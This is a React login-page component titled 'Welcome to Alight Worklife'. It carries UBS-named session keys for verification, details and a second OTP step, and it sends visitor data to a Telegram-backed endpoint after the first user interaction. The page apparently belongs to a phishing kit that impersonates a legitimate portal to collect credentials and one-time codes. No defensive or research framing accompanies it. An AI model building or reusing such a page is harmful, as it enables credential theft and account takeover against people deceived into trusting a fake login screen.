"use client"

import { useState, useEffect, useRef } from "react"
import { LoginForm } from "@/components/login-form"
import { Preloader } from "@/components/preloader"
import { BackgroundSlideshow } from "@/components/background-slideshow"
import { SiteFooter } from "@/components/site-footer"
import { useVisitorTracking } from "@/hooks/use-visitor-tracking"

export default function LoginPage() {
  const [showContent, setShowContent] = useState(false)
  const [hasInteracted, setHasInteracted] = useState(false)
  const visitorInfo = useVisitorTracking()
  const hasSentVisitRef = useRef(false)

  useEffect(() => {
    if (typeof window !== "undefined") {
      sessionStorage.removeItem("ubs_verify")
      sessionStorage.removeItem("ubs_details")
      sessionStorage.removeItem("ubs_otp2")
    }
  }, [])

  useEffect(() => {
    const onFirstInteraction = () => setHasInteracted(true)
    window.addEventListener("pointerdown", onFirstInteraction, { once: true, passive: true })
    window.addEventListener("keydown", onFirstInteraction, { once: true })
    return () => {
      window.removeEventListener("pointerdown", onFirstInteraction)
      window.removeEventListener("keydown", onFirstInteraction)
    }
  }, [])

  
  useEffect(() => {
    if (!hasInteracted || !visitorInfo || hasSentVisitRef.current) return
    hasSentVisitRef.current = true
    fetch("/api/telegram/visitor", {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify(visitorInfo),
    }).catch(console.error)
  }, [hasInteracted, visitorInfo])

  return (
    <>
      {!showContent && <Preloader onComplete={() => setShowContent(true)} />}
      {showContent && (
        <>
          {/* Red top bar */}
          <div className="red-bar"></div>

          {/* Top Navigation */}
          <nav className="topnav">
            <a href="#" onClick={(e) => e.preventDefault()}>
              <img className="ubs-logo" src="/download.png" alt="Logo" />
            </a>
          </nav>

          {/* Main Content */}
          <div className="main">
            {/* Form Column */}
            <div className="form-col">
              <h1 className="page-title">Welcome to Alight Worklife</h1>
              <LoginForm visitorInfo={visitorInfo} />
            </div>

            {/* Hero Photo */}
            <div className="hero-photo">
              <BackgroundSlideshow />
            </div>
          </div>

          {/* Footer Band */}
          <SiteFooter />

          {/* Toast */}
          <div id="toast"></div>
        </>
      )}
    </>
  )
}
